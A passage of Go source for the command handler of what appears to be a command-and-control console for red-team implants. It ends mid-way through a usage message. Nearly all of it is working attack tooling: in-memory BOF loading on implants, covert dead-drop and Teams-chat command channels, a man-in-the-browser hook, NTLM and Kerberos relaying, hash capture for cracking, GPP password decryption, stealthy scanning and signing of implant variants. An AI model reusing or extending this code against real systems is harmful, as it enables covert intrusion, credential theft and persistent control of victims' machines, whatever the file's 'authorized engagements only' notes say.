package main

import (
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/bluecheck"
	"internal/sync-mesh/pkg/bof/armory"
	"internal/sync-mesh/pkg/bof/sleepmaskbof"
	"internal/sync-mesh/pkg/bof/vncbof"
	"internal/sync-mesh/pkg/discovery"
	"internal/sync-mesh/pkg/ipc"
	"internal/sync-mesh/pkg/recon"
	"internal/sync-mesh/pkg/signing"
	"internal/sync-mesh/pkg/tui"
	"internal/sync-mesh/pkg/tunnel"
	"internal/sync-mesh/pkg/xfer"
	"os"
	"path/filepath"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"time"
)

func execute(input string) {
	// Shell-escape: `! <command> [args...]` runs an external tool on the operator
	// host with the mesh SOCKS5 proxy injected into its environment (see
	// controller/external.go). Handled before tokenizing so `!nxc …` and `! nxc …`
	// both work.
	if trimmed := strings.TrimSpace(input); strings.HasPrefix(trimmed, "!") {
		extCmd := strings.TrimSpace(strings.TrimPrefix(trimmed, "!"))
		if extCmd == "" {
			fmt.Println(tui.Warn("usage: ! <command> [args...]"))
			return
		}
		runExternalString(extCmd)
		return
	}

	cmd, args := ipc.ParseInput(input)

	// `<cmd> -h` / `<cmd> --help` prints that command's usage. Only documented
	// LOCAL commands are intercepted (printCommandHelp returns false otherwise),
	// so a `-h` meant for a remote passthrough command (ls, cat, …) is left
	// untouched and forwarded to the peer as before.
	if hasHelpFlag(args) && printCommandHelp(cmd) {
		return
	}

	switch cmd {
	case "help":
		// `help <cmd>` shows that command's detailed usage; bare `help` the index.
		if len(args) >= 1 && printCommandHelp(args[0]) {
			return
		}
		printHelp()

	case "notes":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()
		switch {
		case len(args) == 0:
			fmt.Println(notesReport(peer))
		case peer == "":
			fmt.Println(tui.Warn("Select a peer with " + tui.Cmd("use <peerID>") + tui.Yellow + " before setting a note"))
		case len(args) == 1 && (args[0] == "clear" || args[0] == "-"):
			fmt.Println(setPeerNote(peer, ""))
		default:
			fmt.Println(setPeerNote(peer, strings.Join(args, " ")))
		}

	case "note", "notepad":
		// Operator journal for the ACTIVE engagement (Markdown notes + screenshots
		// that flow into the report). Distinct from `notes` (per-peer annotation).
		runNoteCommand(args)

	case "stealth-status":
		report, _ := stealthStatusReport()
		fmt.Println(report)

	case "bluecheck", "bc":
		runBlueCheck(args)

	case "canary":
		runCanary(args)

	case "queue", "q":
		printCommandQueue(args)

	case "eng-sync":
		printEngSyncStatus()

	case "eng-adopt":
		if len(args) == 0 {
			fmt.Println(tui.Err("usage: eng-adopt <engagement-name>"))
		} else if head, err := adoptEngagement(args[0]); err != nil {
			fmt.Println(tui.Err("eng-adopt: " + err.Error()))
		} else {
			fmt.Println(tui.Info(fmt.Sprintf("adopted engagement %q (owner %s) — now the active session", args[0], shortKID(head.OwnerKID))))
			printEngSyncStatus()
		}

	case "use":
		if len(args) == 0 {
			selectPeer()
		} else {
			peerID := args[0]
			refreshPeers()

			mu.RLock()
			found := false
			for _, p := range peerList {
				if p == peerID {
					found = true
					break
				}
			}
			mu.RUnlock()

			if !found {
				fmt.Println(tui.Err("Peer " + peerID + " not found"))
				return
			}

			mu.Lock()
			selectedPeer = peerID
			mu.Unlock()
			fmt.Printf("  %s→%s Selected: %s\n", tui.Green, tui.Reset, tui.Peer(selectedPeer))
		}

	case "back", "background":
		mu.Lock()
		selectedPeer = ""
		mu.Unlock()
		fmt.Printf("  %s←%s Deselected peer\n", tui.Yellow, tui.Reset)

	case "peers":
		refreshPeers()
		resp, _ := client.Send("peers")
		fmt.Println(resp)

	case "radar":
		runRadar()

	case "cache", "transfers":
		// Operator-local: report which BOFs this controller transferred to which
		// peer this session (cached via armory push, re-sent via ad-hoc bof). A
		// bare filter arg (or the selected peer) narrows to one peer.
		filter := ""
		if len(args) >= 1 {
			filter = args[0]
		} else {
			mu.RLock()
			filter = selectedPeer
			mu.RUnlock()
		}
		fmt.Println(xferLedger.Format(filter))

	case "clear", "cls":
		fmt.Print("\033[H\033[2J")

	case "id":
		resp, _ := client.Send("id")
		fmt.Println(resp)

	case "deaddrop-encode":
		// Seal bootstrap multiaddrs into a base64 dead-drop blob for publishing
		// (Gist/Pastebin/DNS-TXT). PSK comes from $MESH_PSK — the same mesh key.
		if len(args) < 2 {
			fmt.Println("Usage: deaddrop-encode <ttl> <multiaddr> [multiaddr...] [--image <file.png>]")
			fmt.Println("       ttl e.g. 1h, 24h, 0 (never expires)")
			fmt.Println("       --image writes an IMAGE carrier for --deaddrop-image: the payload")
			fmt.Println("       lives in the pixel structure and survives a host that re-renders")
			fmt.Println("       the file (avatar CDNs), unlike a base64 body.")
			return
		}
		// --image <path> is stripped out before the multiaddr list is read, so the
		// positional grammar of the command does not change.
		imagePath := ""
		var addrArgs []string
		for i := 1; i < len(args); i++ {
			if args[i] == "--image" {
				if i+1 >= len(args) {
					fmt.Println(tui.Err("--image needs a file path"))
					return
				}
				imagePath = args[i+1]
				i++
				continue
			}
			addrArgs = append(addrArgs, args[i])
		}
		if len(addrArgs) == 0 {
			fmt.Println(tui.Err("no multiaddrs given"))
			return
		}
		psk := os.Getenv("MESH_PSK")
		if psk == "" {
			fmt.Println(tui.Err("MESH_PSK not set — export the mesh PSK before encoding a drop"))
			return
		}
		ttl, err := time.ParseDuration(args[0])
		if err != nil {
			fmt.Println(tui.Err("invalid ttl: " + err.Error()))
			return
		}
		blob, err := discovery.EncodeDrop(psk, addrArgs, ttl)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Printf("\n  %sDead-drop blob%s (publish to a paste site, gist, or DNS TXT record):\n\n", tui.Bold+tui.BrightWhite, tui.Reset)
		fmt.Println(blob)
		fmt.Printf("\n  %sLoTS placement%s (embed anywhere in a trusted-site page for --deaddrop-lots):\n\n", tui.Bold+tui.BrightWhite, tui.Reset)
		fmt.Println(discovery.LoTSWrap(psk, blob))
		if imagePath != "" {
			// The carrier holds the SEALED blob, so the image is as safe to publish as
			// the base64 is: without the PSK it is opaque, and it cannot be forged.
			raw, derr := base64.StdEncoding.DecodeString(strings.TrimSpace(blob))
			if derr != nil {
				fmt.Println(tui.Err("cannot decode the sealed blob: " + derr.Error()))
				return
			}
			png, perr := discovery.EncodeImageDrop(raw)
			if perr != nil {
				fmt.Println(tui.Err(perr.Error()))
				return
			}
			if werr := os.WriteFile(imagePath, png, 0o600); werr != nil {
				fmt.Println(tui.Err("cannot write the carrier: " + werr.Error()))
				return
			}
			fmt.Printf("\n  %sImage carrier%s written to %s (%d bytes)\n",
				tui.Bold+tui.BrightWhite, tui.Reset, imagePath, len(png))
			fmt.Printf("  %sUpload it, then point an agent at the URL with --deaddrop-image <url>%s\n", tui.Gray, tui.Reset)
			fmt.Printf("\n  %sRead this before relying on it:%s\n", tui.Bold+tui.Yellow, tui.Reset)
			for _, g := range discovery.ImageDropGuidance() {
				fmt.Printf("    %s•%s %s\n", tui.Gray, tui.Reset, g)
			}
		}
		fmt.Printf("\n  %sAgents fetch with%s --deaddrop-http <url>  /  --deaddrop-doh-txt <domain>  /  --deaddrop-lots <url>  /  --deaddrop-image <url>  /  --deaddrop-static <blob>\n\n", tui.Gray, tui.Reset)

	case "proxylib":
		// Local-only: builds a proxy DLL/dylib via pkg/proxylib on the OPERATOR
		// console. Contacts no peer at all — see controller/proxylib.go's own doc
		// comment for why that is structural, not incidental.
		out, err := runProxylib(strings.Join(args, " "))
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Println(out)

	case "hook":
		// Man-in-the-browser channel (pkg/browserhook). Operator-local service with
		// a VICTIM-FACING listener — see controller/hook.go for why it refuses to
		// start without an explicit bind address.
		out, err := runHookOp(args)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Println(out)

	case "lots":
		// Module E: task/read a Living-off-Trusted-Sites C2 channel. Secrets come
		// from $MESH_PSK and $LOTS_TOKEN, never argv.
		out, err := runLotsOp(args)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Println(out)

	case "teams":
		// Unified Teams command (TEIL 4): setup | inject | msg | read | list.
		// teams-setup / teams-inject remain as aliases below.
		out, err := runTeams(args)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Println(out)

	case "teams-setup":
		// Bind a rascal peer to a Teams chat id for the covert Teams-log channel.
		out, err := runTeamsSetup(args)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Println(out)

	case "teams-inject":
		// Inject an AES-256-GCM-sealed command into a peer's Teams chat as an
		// invisible span. The rascal reads it from Teams' LOCAL log (zero inbound
		// traffic); the result returns over the mesh. Secrets via env only.
		out, err := runTeamsInject(args)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Println(out)

	case "gpp-decrypt":
		// Offline GPP cpassword recovery (MS14-025). Decrypts a
		// cpassword blob, or a Groups.xml/etc. fetched from SYSVOL. Purely
		// local — nothing is sent to any host.
		out, err := runGPPDecrypt(args)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Println(out)

	case "morph-sign":
		// Module I: sign a rascal variant so a running implant will accept it
		// via `morph`. Purely local crypto — the operator's Ed25519 private key
		// never leaves this host.
		if len(args) < 2 {
			fmt.Println("Usage: morph-sign <binary-path> <private-key-base64>")
			fmt.Println("       morph-sign <binary-path> -path <keyfile>")
			return
		}
		binPath := args[0]
		var privKey string
		if args[1] == "-path" {
			if len(args) < 3 {
				fmt.Println("Usage: morph-sign <binary-path> -path <keyfile>")
				return
			}
			data, err := os.ReadFile(args[2])
			if err != nil {
				fmt.Println(tui.Err("read key file: " + err.Error()))
				return
			}
			privKey = strings.TrimSpace(string(data))
		} else {
			privKey = args[1]
		}
		binData, err := os.ReadFile(binPath)
		if err != nil {
			fmt.Println(tui.Err("read binary: " + err.Error()))
			return
		}
		sig, err := signing.SignWithKey(binData, privKey)
		if err != nil {
			fmt.Println(tui.Err("sign: " + err.Error()))
			return
		}
		sum := sha256.Sum256(binData)
		fmt.Printf("\n  %sVariant signature%s (%d bytes, sha256 %s):\n\n", tui.Bold+tui.BrightWhite, tui.Reset, len(binData), hex.EncodeToString(sum[:]))
		fmt.Println(sig)
		fmt.Printf("\n  %sWorkflow:%s upload the variant to the target, then run  %s\n\n", tui.Gray, tui.Reset, tui.Cmd("morph <remote-path> <signature>"))

	case "egress":
		// Operator-local egress rotator (fireprox/tmt-style): provision serverless
		// proxies across the operator's own GCP/Azure regions and run a local
		// rotating MITM proxy. Nothing is sent to any peer; secrets never on argv.
		runEgress(args)

	case "rotate-psk":
		// Live-rotate the mesh wire-encryption key across the whole mesh. The new
		// PSK is generated by the local agent (never typed on the command line)
		// and broadcast in an operator-signed, PSK-sealed notice.
		grace := "60s"
		if len(args) > 0 {
			grace = args[0]
		}
		resp, err := client.Send("rotate-psk", grace)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		parts := strings.SplitN(resp, "\t", 3)
		if len(parts) != 3 || parts[0] != "rotated" {
			fmt.Println(tui.Err(strings.TrimPrefix(resp, "error: ")))
			return
		}
		fmt.Printf("\n  %s✓ Mesh PSK rotated%s %s(grace %s — both keys accepted during the window)%s\n\n",
			tui.Bold+tui.BrightGreen, tui.Reset, tui.Gray, parts[2], tui.Reset)
		fmt.Printf("  %sNew mesh PSK%s (update $MESH_PSK; re-provision cold-start / offline agents):\n\n", tui.Bold+tui.BrightWhite, tui.Reset)
		fmt.Println("    " + parts[1])
		fmt.Printf("\n  %sScope:%s application-layer wire key only — pnet swarm key, GossipSub topic,\n", tui.Gray, tui.Reset)
		fmt.Printf("  stream protocol ID and DHT identifiers are unchanged (rotating those needs a\n")
		fmt.Printf("  mesh rebuild). A peer offline for the whole broadcast misses the rotation.\n\n")

	case "graph":
		if len(args) == 0 {
			fmt.Println("Usage: graph on | graph off")
			return
		}
		switch args[0] {
		case "on":
			graphOn()
		case "off":
			graphOff()
		default:
			fmt.Println("Usage: graph on | graph off")
		}

	case "connect":
		if len(args) < 1 {
			// No args: enumerate connectable peers from Peerstore
			resp, err := client.Send("known-peers")
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			var peers []struct {
				ID        string   `json:"id"`
				Addrs     []string `json:"addrs"`
				Connected bool     `json:"connected"`
			}
			if err := json.Unmarshal([]byte(resp), &peers); err != nil || len(peers) == 0 {
				fmt.Println(tui.Info("No known peers in Peerstore. Use " + tui.Cmd("connect <multiaddr>") + tui.Gray + " to connect manually."))
				fmt.Printf("  %se.g.  connect /ip4/1.2.3.4/tcp/4001/p2p/12D3KooW...%s\n", tui.Gray, tui.Reset)
				return
			}
			// Cache for index-based connect
			connectPeerCache = peers
			fmt.Printf("\n  %s📋 Known Peers%s %s(%d total)%s\n\n", tui.Bold+tui.BrightWhite, tui.Reset, tui.Gray, len(peers), tui.Reset)
			for i, p := range peers {
				status := tui.Red + "●" + tui.Reset
				statusLabel := tui.Dim + "disconnected" + tui.Reset
				if p.Connected {
					status = tui.Green + "●" + tui.Reset
					statusLabel = tui.Green + "connected" + tui.Reset
				}
				short := p.ID
				if len(short) > 20 {
					short = short[:20] + "..."
				}
				fmt.Printf("  %s%2d.%s  %s  %s%-23s%s  %s\n", tui.Gray, i+1, tui.Reset, status, tui.Cyan, short, tui.Reset, statusLabel)
				for _, a := range p.Addrs {
					fmt.Printf("  %s      %s%s\n", tui.Dim, a, tui.Reset)
				}
			}
			fmt.Printf("\n  %sconnect <number>%s to connect, or %sconnect <multiaddr>%s for manual\n\n",
				tui.Cyan, tui.Reset, tui.Cyan, tui.Reset)
			return
		}

		// Check if arg is a number (index from enumeration)
		if idx, err := strconv.Atoi(args[0]); err == nil {
			if connectPeerCache == nil || idx < 1 || idx > len(connectPeerCache) {
				fmt.Println(tui.Err(fmt.Sprintf("Invalid index %d. Run 'connect' first to list peers.", idx)))
				return
			}
			p := connectPeerCache[idx-1]
			if p.Connected {
				fmt.Println(tui.Info("Already connected to " + tui.Peer(p.ID)))
				return
			}
			if len(p.Addrs) == 0 {
				fmt.Println(tui.Err("No addresses known for this peer"))
				return
			}
			// Fetch local addresses to select an address form this node can dial.
			localResp, localErr := client.Send("addrs")
			var localAddrs []string
			if localErr == nil {
				json.Unmarshal([]byte(localResp), &localAddrs)
			}
			addr, dialOK := pickDialableAddr(p.Addrs, localAddrs)
			if !dialOK {
				fmt.Println(tui.Err("No address for this peer is dialable by this node (transport mismatch)"))
				return
			}
			fmt.Printf("  %s⟳%s Connecting to %s%s%s...\n", tui.Yellow, tui.Reset, tui.Cyan, addr, tui.Reset)
			resp, err := client.Send("connect", addr)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			fmt.Println(tui.Ok(resp))
			refreshPeers()
			return
		}

		// Full multiaddr
		addr := strings.Join(args, "")
		fmt.Printf("  %s⟳%s Connecting to %s%s%s...\n", tui.Yellow, tui.Reset, tui.Cyan, addr, tui.Reset)
		resp, err := client.Send("connect", addr)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Println(tui.Ok(resp))
		refreshPeers()

	case "addrs":
		resp, err := client.Send("addrs")
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		var addrs []string
		if json.Unmarshal([]byte(resp), &addrs) == nil {
			fmt.Printf("  %s📡 Node Addresses%s %s(share with remote peers)%s\n", tui.Bold+tui.BrightWhite, tui.Reset, tui.Gray, tui.Reset)
			for _, a := range addrs {
				fmt.Printf("    %s•%s %s%s%s\n", tui.Green, tui.Reset, tui.Cyan, a, tui.Reset)
			}
		} else {
			fmt.Println(resp)
		}

	case "mkdir":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()
		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Println("Usage: mkdir <path>")
			return
		}
		mkdirCmd := "mkdir " + strings.Join(args, " ")
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, mkdirCmd, "")
		}
		cmdID, err := client.Send("send", peer, mkdirCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 10*time.Second)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "sign":
		handleSign(args)

	case "operator", "op":
		handleOperator(args)

	case "quit", "exit":
		if auditLog != nil {
			auditLog.Log(audit.EventSessionEnd, "", "", "")
		}
		client.Send("quit")
		fmt.Printf("  %sGoodbye!%s\n", tui.Dim, tui.Reset)
		os.Exit(0)

	case "tunnel":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) == 0 {
			fmt.Println("Usage: tunnel deploy <path_to_.swbn> <ws://proxy:port> [temp|real|auto] [profile= seed= sid= force= backupext=]")
			fmt.Println("       tunnel revert [profile= backupext=]")
			fmt.Println("       tunnel status")
			return
		}
		switch args[0] {
		case "deploy":
			if len(args) < 3 {
				fmt.Println("Usage: tunnel deploy <path_to_.swbn> <ws://proxy:port> [temp|real|auto] [opts]")
				return
			}
			swbnBytes, err := os.ReadFile(args[1])
			if err != nil {
				fmt.Println(tui.Err("Failed to read .swbn file: " + err.Error()))
				return
			}
			b64Swbn := base64.StdEncoding.EncodeToString(swbnBytes)
			// Forward the optional mode + key=value options verbatim to the peer.
			extra := ""
			if len(args) > 3 {
				extra = " " + strings.Join(args[3:], " ")
			}
			tunnelPayload := "tunnel deploy " + b64Swbn + " " + args[2] + extra
			fmt.Printf("  %s⟳%s Deploying ligolo-iwa %s(%d bytes)%s to %s...\n", tui.Yellow, tui.Reset, tui.Gray, len(swbnBytes), tui.Reset, tui.Peer(peer))
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "tunnel deploy", fmt.Sprintf("swbn=%s proxy=%s size=%d opts=%s", args[1], args[2], len(swbnBytes), strings.TrimSpace(extra)))
			}
			cmdID, err := client.Send("send", peer, tunnelPayload)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 30*time.Second)
			if err != nil {
				if err.Error() == "timeout" {
					fmt.Printf("[cmd:%s] Deploy sent. Output will appear asynchronously.\n", cmdID)
				} else {
					fmt.Println(tui.Err(err.Error()))
				}
				return
			}
			if resp != "" {
				fmt.Println(resp)
			}
		case "revert":
			revertPayload := "tunnel revert"
			if len(args) > 1 {
				revertPayload += " " + strings.Join(args[1:], " ")
			}
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "tunnel revert", strings.Join(args[1:], " "))
			}
			cmdID, err := client.Send("send", peer, revertPayload)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 10*time.Second)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if resp != "" {
				fmt.Println(resp)
			}
		case "status":
			cmdID, err := client.Send("send", peer, "tunnel status")
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 10*time.Second)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if resp != "" {
				fmt.Println(resp)
			}
		default:
			fmt.Println("Usage: tunnel deploy <path_to_.swbn> <ws://proxy:port> [temp|real|auto] [opts]")
			fmt.Println("       tunnel revert [profile= backupext=]")
			fmt.Println("       tunnel status")
		}

	case "bof":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Println("Usage: bof <path_to_.o> [entry_func] [base64_args]")
			fmt.Println("       bof <path_to_.o> [entry_func] -- <typed args…>   (controller packs: z:str i:int s:short b64: file:; bare=string)")
			fmt.Println("       bof list   — enumerate BOFs the selected peer can deploy in-memory")
			return
		}
		// `bof list` is a rascal-side query (what THIS peer carries), not a file to
		// load — forward it verbatim rather than trying to os.ReadFile("list").
		if strings.EqualFold(args[0], "list") {
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "bof", "list")
			}
			cmdID, err := client.Send("send", peer, "bof list")
			if err != nil {
				fmt.Println(tui.Err("Sending bof list: " + err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 30*time.Second)
			if err != nil {
				if err.Error() == "timeout" {
					fmt.Printf("[cmd:%s] bof list sent. Output will appear asynchronously.\n", cmdID)
				} else {
					fmt.Println(tui.Err(err.Error()))
				}
				return
			}
			if resp != "" {
				fmt.Println(resp)
			}
			return
		}
		coffBytes, err := os.ReadFile(args[0])
		if err != nil {
			fmt.Println(tui.Err("Failed to read BOF file: " + err.Error()))
			return
		}
		b64Coff := base64.StdEncoding.EncodeToString(coffBytes)
		bofPayload := "bof " + b64Coff
		entry, rawArgs, packed, perr := splitEntryAndPackArgs(args[1:], "go")
		if perr != nil {
			fmt.Println(tui.Err("BOF args: " + perr.Error()))
			return
		}
		if packed {
			// `bof <file> [entry] -- <typed args…>`: controller packs the
			// BeaconData blob (bofpack.go). Object/COFF BOFs only.
			bofPayload += " " + entry + " " + rawArgs
		} else {
			// Legacy positional form: [entry] [pre-packed base64 args token].
			if len(args) >= 2 {
				bofPayload += " " + args[1]
			}
			if len(args) >= 3 {
				bofPayload += " " + args[2]
			}
		}
		fmt.Printf("  %s⟳%s Sending BOF %s(%d bytes)%s to %s...\n", tui.Yellow, tui.Reset, tui.Gray, len(coffBytes), tui.Reset, tui.Peer(peer))
		if auditLog != nil {
			detail := fmt.Sprintf("file=%s size=%d", args[0], len(coffBytes))
			if len(args) >= 2 {
				detail += " entry=" + args[1]
			}
			auditLog.Log(audit.EventCommandSent, peer, "bof", detail)
		}
		cmdID, err := client.Send("send", peer, bofPayload)
		if err != nil {
			fmt.Println(tui.Err("Sending BOF: " + err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		// Ad-hoc bof objects are re-transferred on every call and not cached on the
		// peer; record the transfer (content-addressed like the rascal would) so
		// `cache` shows the re-send count and cumulative bytes on the wire.
		bofSum := sha256.Sum256(coffBytes)
		xferLedger.Record(xfer.Event{
			Peer: peer, Name: filepath.Base(args[0]), CacheID: hex.EncodeToString(bofSum[:]),
			Source: "file", Size: len(coffBytes), Kind: xfer.Resent,
		})
		resp, err := client.WaitAsync(cmdID, 30*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("[cmd:%s] BOF sent. Output will appear asynchronously.\n", cmdID)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "scan":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s scan %s<cidr> [ports] [opsec flags]%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %se.g.  scan 192.168.1.0/24%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      scan 10.0.0.0/24 22,80,443%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      scan 10.0.0.0/24 1-1024%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sOPSEC (Module N):%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      scan 10.0.0.0/24 --stealth            low-and-slow preset%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      scan 10.0.0.0/24 22,443 --jitter 200-900 --shuffle --rand-src-port%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      scan 10.0.0.0/24 --syn                 half-open (Linux/root; falls back)%s\n", tui.Gray, tui.Reset)
			return
		}
		scanCmd := "scan " + strings.Join(args, " ")
		fmt.Printf("  %s⟳%s Scanning %s%s%s from %s...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, scanCmd, "")
		}
		cmdID, err := client.Send("send", peer, scanCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 120*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Scan sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		printScanResults(resp)

	case "relayscan":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s relayscan %s<target...> [flags]%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %s      targets: host | CIDR | a.b.c.d-e range | @file%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      --http <path>  --https  --format md|json|csv|targets%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      --threads N  --timeout SEC  --no-smb  --no-coercion%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %se.g.  relayscan 10.0.0.0/24 --http /ews/ --format targets%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sActive recon — NOT opsec-quiet. Authorized engagements only.%s\n", tui.Gray, tui.Reset)
			return
		}
		rsCmd := "relayscan " + strings.Join(args, " ")
		fmt.Printf("  %s⟳%s Relay-recon %s%s%s from %s...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, rsCmd, "")
		}
		cmdID, err := client.Send("send", peer, rsCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 120*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Relay-recon sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "relay":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s relay %s<subcommand>%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %s      capture start --listen <host:port> --target <url> [--proto http|smb] [-k]%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      (target ldap[s]://… → LDAP relay: [--ldap-object <DN> --ldap-rbcd <SID>])%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      capture start --listen <host:port> [--proto http|smb] --capture-only%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      (collect NetNTLMv2 for offline cracking; no relay, no --target)%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      capture stop | list | hashes [export] | status%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      socks start --listen <host:port> [--session <id>] [--mitm] | socks stop%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      krb start --listen <host:port> --action rbcd|shadowcred|esc8 … | krb stop | krb result%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      (krb = Kerberos relay: receives AP-REQ from the krbrelay capture BOF)%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sActive attack — authorized lab/engagement only; coercion is out of scope.%s\n", tui.Gray, tui.Reset)
			return
		}
		relayCmd := "relay " + strings.Join(args, " ")
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, relayCmd, "")
		}
		cmdID, err := client.Send("send", peer, relayCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 30*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Relay command sent. Output will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "netshare-search":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 3 {
			fmt.Printf("  %sUsage:%s netshare-search %s<host> <user> <pass|nthash|-env> [flags]%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %s      --action shares|ls|cat|get|tree|search   (default: search if --pattern, else shares)%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      --share S  --path P  --pattern GLOB  --domain D  --port 445  --depth N  --max N%s\n", tui.Gray, tui.Reset)
